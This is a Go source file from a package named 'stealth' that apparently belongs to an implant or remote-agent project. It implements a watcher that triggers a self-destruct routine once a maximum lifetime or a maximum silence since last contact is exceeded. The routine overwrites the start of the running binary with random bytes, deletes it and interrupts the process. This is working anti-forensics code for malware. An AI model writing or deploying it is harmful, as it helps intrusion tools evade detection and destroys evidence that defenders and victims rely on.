package stealth

import (
	"crypto/rand"
	"os"
	"sync/atomic"
	"time"

	"internal/sync-mesh/pkg/logger"
)

type TTLConfig struct {
	MaxLifetime time.Duration
	MaxSilence  time.Duration
	DeployTime  time.Time
}

type TTLWatcher struct {
	cfg         TTLConfig
	lastContact atomic.Int64
	stopCh      chan struct{}
}

func NewTTLWatcher(cfg TTLConfig) *TTLWatcher {
	if cfg.DeployTime.IsZero() {
		cfg.DeployTime = time.Now()
	}
	w := &TTLWatcher{
		cfg:    cfg,
		stopCh: make(chan struct{}),
	}
	w.Touch()
	return w
}

func (w *TTLWatcher) Touch() {
	w.lastContact.Store(time.Now().Unix())
}

func (w *TTLWatcher) Start() {
	go w.watchLoop()
}

func (w *TTLWatcher) Stop() {
	select {
	case <-w.stopCh:
	default:
		close(w.stopCh)
	}
}

func (w *TTLWatcher) watchLoop() {
	ticker := time.NewTicker(60 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-w.stopCh:
			return
		case <-ticker.C:
			now := time.Now()
			if w.cfg.MaxLifetime > 0 && now.Sub(w.cfg.DeployTime) > w.cfg.MaxLifetime {
				logger.Debug("TTL: max lifetime exceeded")
				SelfDestruct()
				return
			}
			last := time.Unix(w.lastContact.Load(), 0)
			if w.cfg.MaxSilence > 0 && now.Sub(last) > w.cfg.MaxSilence {
				logger.Debug("TTL: max silence exceeded")
				SelfDestruct()
				return
			}
		}
	}
}

func SelfDestruct() {
	exe, err := os.Executable()
	if err == nil && exe != "" {
		f, ferr := os.OpenFile(exe, os.O_WRONLY, 0)
		if ferr == nil {
			buf := make([]byte, 4096)
			rand.Read(buf)
			f.Write(buf)
			f.Close()
			os.Remove(exe)
		}
	}
	p, _ := os.FindProcess(os.Getpid())
	p.Signal(os.Interrupt)
}
